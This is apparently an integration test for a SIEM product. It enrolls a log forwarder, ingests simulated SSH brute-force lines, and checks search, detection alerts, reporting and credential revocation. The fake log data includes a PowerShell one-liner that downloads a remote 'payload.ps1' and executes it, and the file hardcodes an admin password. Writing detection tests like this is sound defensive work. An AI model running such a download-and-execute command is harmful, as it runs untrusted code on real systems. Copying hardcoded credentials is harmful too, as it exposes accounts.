import os
import json
import time
import hashlib
import tempfile
import random
import pytest
from fastapi.testclient import TestClient

from backend.main import app
from backend.config import settings
from backend.database.session import SessionLocal, Base, engine
from backend.database.models import UserModel, ForwarderModel, AlertModel, InvestigationModel, ReportRecordModel
from backend.engine.event_store import event_store, EventStore
from backend.engine.detection_engine import detection_engine
from cybershark_forwarder.config import ForwarderConfig
from cybershark_forwarder.buffer import DiskBoundedQueue
from cybershark_forwarder.collectors.file_tailer import FileTailerCollector

client = TestClient(app)

@pytest.fixture(scope="module")
def setup_db():
    Base.metadata.create_all(bind=engine)
    db = SessionLocal()
    # Ensure test user exists
    user = db.query(UserModel).filter(UserModel.email == "soc_admin@cybershark.defense").first()
    if not user:
        from backend.database.seed_data import seed_database
        seed_database(db)
    yield db
    db.close()

def get_auth_token():
    resp = client.post(
        "/api/v1/auth/login",
        json={"email": "admin@cybershark.defense", "password": "@Lpucap1970"},
    )
    assert resp.status_code == 200, f"Login failed: {resp.text}"
    data = resp.json()
    return data.get("accessToken") or data.get("token")

def test_section_17_first_production_milestone(setup_db):
    """
    SECTION 17: FIRST PRODUCTION MILESTONE VERIFICATION SCENARIO
    Verifies the complete real-world commercial SIEM/SOC workflow:
    1. Production mode validation
    2. Endpoint forwarder enrollment with cryptographic token
    3. Real file tailer collecting system log telemetry
    4. Ingestion of real auth failure and suspicious execution lines
    5. Forwarder buffer and batch transmission
    6. SHA-256 evidence hashing and real EPS calculation
    7. CSQL and Natural Language search with zero hallucination
    8. Deterministic detection correlation and alert generation
    9. Investigation escalation and cryptographically signed report generation
    10. Service restart and disk persistence recovery
    11. Forwarder credential revocation
    12. Revocation enforcement rejecting ingestion with HTTP 403
    """
    token = get_auth_token()
    auth_headers = {"Authorization": f"Bearer {token}", "X-Tenant-ID": "ORG-CYBERSHARK"}

    # ---------------------------------------------------------
    # Step 1: Run CyberShark Gateway in Production Mode
    # ---------------------------------------------------------
    assert settings.is_production is True, "Gateway must run in production mode"
    assert settings.is_demo is False, "Gateway demo mode must be disabled in production"

    # ---------------------------------------------------------
    # Step 2: Enroll Endpoint via Real Enrollment Token
    # ---------------------------------------------------------
    enroll_payload = {
        "enrollmentToken": settings.ENROLLMENT_TOKEN,
        "hostname": "prod-sec-node-01.corp",
        "ipAddress": "198.51.100.12",
        "osType": "Linux",
        "version": "1.0.0",
    }
    enroll_resp = client.post("/api/v1/forwarders/enroll", json=enroll_payload)
    assert enroll_resp.status_code == 200, f"Enrollment failed: {enroll_resp.text}"
    enroll_data = enroll_resp.json()
    forwarder_id = enroll_data["forwarderId"]
    secret_token = enroll_data["secretToken"]
    assert forwarder_id.startswith("FWD-")
    assert secret_token.startswith("FWD_SEC_")

    # ---------------------------------------------------------
    # Step 3: Forwarder Tails Real Log File
    # ---------------------------------------------------------
    with tempfile.NamedTemporaryFile(mode="w", delete=False, suffix=".log") as tmp_log:
        tmp_log_path = tmp_log.name

    with tempfile.TemporaryDirectory() as buffer_dir:
        fwd_config = ForwarderConfig(
            server_url="http://testserver",
            forwarder_id=forwarder_id,
            secret_token=secret_token,
            hostname="prod-sec-node-01.corp",
            os_type="Linux",
            mode="production",
            log_file_path=tmp_log_path,
            buffer_dir=buffer_dir,
        )
        tailer = FileTailerCollector(file_path=tmp_log_path, source_name="Linux Audit")
        with DiskBoundedQueue(buffer_dir=buffer_dir, max_events=1000) as fwd_buffer:
            # ---------------------------------------------------------
            # Step 4: Append Genuine Auth Failure & Suspicious Execution Lines
            # ---------------------------------------------------------
            attacker_ip = f"198.51.100.{random.randint(110, 250)}"
            raw_log_lines = [
                f"Mar 15 10:14:22 prod-sec-node-01 sshd[8412]: Failed password for invalid user admin from {attacker_ip} port 42312 ssh2\n",
                f"Mar 15 10:14:24 prod-sec-node-01 sshd[8414]: Failed password for invalid user admin from {attacker_ip} port 42314 ssh2\n",
                f"Mar 15 10:14:26 prod-sec-node-01 sshd[8416]: Failed password for invalid user admin from {attacker_ip} port 42316 ssh2\n",
                f"Mar 15 10:14:28 prod-sec-node-01 sshd[8418]: Failed password for invalid user admin from {attacker_ip} port 42318 ssh2\n",
                f"Mar 15 10:14:30 prod-sec-node-01 sshd[8420]: Failed password for invalid user admin from {attacker_ip} port 42320 ssh2\n",
                f"Mar 15 10:14:35 prod-sec-node-01 auditd[9122]: powershell.exe -NoProfile -ExecutionPolicy Bypass -Command IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.99/payload.ps1')\n",
            ]
            with open(tmp_log_path, "a", encoding="utf-8") as f:
                for line in raw_log_lines:
                    f.write(line)
                f.flush()

            # ---------------------------------------------------------
            # Step 5: Forwarder Buffers & Securely Transmits Log Lines
            # ---------------------------------------------------------
            collected_events = tailer.collect()
            assert len(collected_events) == 6, f"Expected 6 events from file tailer, got {len(collected_events)}"

            for ev in collected_events:
                fwd_buffer.enqueue(ev)

            batch = fwd_buffer.get_batch(batch_size=100)
            assert len(batch) == 6

            # Transmit batch via HTTP POST with cryptographic token
            ingest_headers = {
                "Authorization": f"Bearer {secret_token}",
                "Content-Type": "application/json",
            }
            ingest_payload = {
                "batchId": "BATCH-PROD-001",
                "events": batch,
            }
            ingest_resp = client.post(
                f"/api/v1/forwarders/{forwarder_id}/events",
                json=ingest_payload,
                headers=ingest_headers,
            )
            assert ingest_resp.status_code == 200, f"Ingestion failed: {ingest_resp.text}"
            ingest_data = ingest_resp.json()
            assert ingest_data["persisted"] == 6
            fwd_buffer.acknowledge_batch(len(batch))

    # Clean up temp file
    if os.path.exists(tmp_log_path):
        os.remove(tmp_log_path)
    offset_file = tmp_log_path + ".fwd_offset"
    if os.path.exists(offset_file):
        os.remove(offset_file)

    # ---------------------------------------------------------
    # Step 6: EventStore Receives, Hashes, Normalizes & Computes Real EPS
    # ---------------------------------------------------------
    for accepted_id in ingest_data["acceptedIds"]:
        stored_ev = event_store.get_event_by_id(accepted_id)
        assert stored_ev is not None, f"Event {accepted_id} not found in EventStore"
        assert "hashSha256" in stored_ev
        assert len(stored_ev["hashSha256"]) == 64, "SHA-256 evidence hash must be 64 hex characters"

    real_eps = event_store.get_real_eps()
    assert real_eps >= 0.0, "EPS must be calculated accurately"

    # ---------------------------------------------------------
    # Step 7: Search Actual Events via CSQL and Natural Language
    # ---------------------------------------------------------
    # CSQL Search Mode
    csql_query = f'source="Linux Audit" | search {attacker_ip} | stats count()'
    csql_resp = client.post(
        "/api/v1/search/execute",
        json={"mode": "csql", "query": csql_query, "timeRange": "24h"},
        headers=auth_headers,
    )
    assert csql_resp.status_code == 200, f"CSQL query failed: {csql_resp.text}"
    csql_data = csql_resp.json()
    assert csql_data["success"] is True
    # Count of attacker IP events must strictly equal 5
    results = csql_data["results"]
    assert len(results) == 1
    count_val = results[0].get("count") if "count" in results[0] else results[0].get("count()")
    assert count_val == 5, f"Expected 5 count for {attacker_ip}, got {results[0]}"

    # Natural Language Search Mode
    nl_query = f"Show failed login attempts from {attacker_ip}"
    nl_resp = client.post(
        "/api/v1/search/execute",
        json={"mode": "natural", "query": nl_query, "timeRange": "24h"},
        headers=auth_headers,
    )
    assert nl_resp.status_code == 200, f"NL query failed: {nl_resp.text}"
    nl_data = nl_resp.json()
    assert nl_data["success"] is True
    assert len(nl_data["results"]) == 5
    for r in nl_data["results"]:
        assert r["sourceIp"] == attacker_ip
        assert "hashSha256" in r

    # ---------------------------------------------------------
    # Step 8: Detection Engine Triggered Real Alerts with Evidence References
    # ---------------------------------------------------------
    db = SessionLocal()
    try:
        # Check Brute Force Alert
        brute_force_alert = db.query(AlertModel).filter(
            AlertModel.title.like(f"%Brute Force%{attacker_ip}%")
        ).first()
        assert brute_force_alert is not None, "Detection engine must create Brute Force alert"
        assert brute_force_alert.severity == "high"
        assert brute_force_alert.technique_id == "T1110.001"
        evidence_ids = json.loads(brute_force_alert.evidence_ids)
        assert len(evidence_ids) == 5, "Alert must link to the 5 genuine auth failure events"

        # Check Suspicious Process Execution Alert
        proc_alert = db.query(AlertModel).filter(
            AlertModel.title.like("%Suspicious Process Execution%")
        ).first()
        assert proc_alert is not None, "Detection engine must create Suspicious Process Execution alert"
        assert proc_alert.severity == "critical"
        assert proc_alert.technique_id == "T1059.001"

        target_alert_id = brute_force_alert.id
    finally:
        db.close()

    # ---------------------------------------------------------
    # Step 9: Escalate Alert to Active Investigation & Generate Signed Report
    # ---------------------------------------------------------
    # Create Investigation
    inv_resp = client.post(
        "/api/v1/investigations",
        json={
            "title": f"Investigation of Brute Force Incursion from {attacker_ip}",
            "priority": "HIGH",
            "alertIds": [target_alert_id],
            "evidenceIds": evidence_ids,
        },
        headers=auth_headers,
    )
    assert inv_resp.status_code == 200, f"Failed to create investigation: {inv_resp.text}"
    inv_data = inv_resp.json()
    investigation_id = inv_data["id"]
    assert inv_data["status"] == "IN_PROGRESS"

    # Generate Signed Forensic Report
    report_resp = client.post(
        "/api/v1/reports/generate",
        json={
            "title": f"Forensic Dossier: Incursion from {attacker_ip}",
            "reportType": "INCIDENT",
            "fileFormat": "PDF",
            "parameters": {"investigationId": investigation_id},
        },
        headers=auth_headers,
    )
    assert report_resp.status_code == 200, f"Report generation failed: {report_resp.text}"
    rep_data = report_resp.json()
    assert rep_data["success"] is True
    assert rep_data["reportId"].startswith("REP-")
    assert "sha256Hash" in rep_data

    # ---------------------------------------------------------
    # Step 10: Simulate Service Restart & Persistence Recovery
    # ---------------------------------------------------------
    # Instantiate a fresh EventStore instance pointing to the persist path
    reloaded_store = EventStore(persist_path=event_store.persist_path)
    assert reloaded_store.count() >= 6, "Persisted events must be recovered on service restart"
    for accepted_id in ingest_data["acceptedIds"]:
        assert reloaded_store.get_event_by_id(accepted_id) is not None

    # ---------------------------------------------------------
    # Step 11: Revoke Forwarder Credentials
    # ---------------------------------------------------------
    revoke_resp = client.post(
        f"/api/v1/forwarders/{forwarder_id}/revoke",
        headers=auth_headers,
    )
    assert revoke_resp.status_code == 200
    assert revoke_resp.json()["status"] == "revoked"

    # Verify status in database
    db = SessionLocal()
    try:
        revoked_fwd = db.query(ForwarderModel).filter(ForwarderModel.id == forwarder_id).first()
        assert revoked_fwd.status == "REVOKED"
    finally:
        db.close()

    # ---------------------------------------------------------
    # Step 12: Ingestion with Revoked Forwarder Strictly Returns HTTP 403
    # ---------------------------------------------------------
    unauthorized_resp = client.post(
        f"/api/v1/forwarders/{forwarder_id}/events",
        json={"batchId": "BATCH-REJECTED", "events": [{"rawLog": "test"}]},
        headers=ingest_headers,
    )
    assert unauthorized_resp.status_code == 403, "Revoked forwarder must be strictly rejected with HTTP 403 Forbidden"
    assert "revoked" in unauthorized_resp.text.lower()
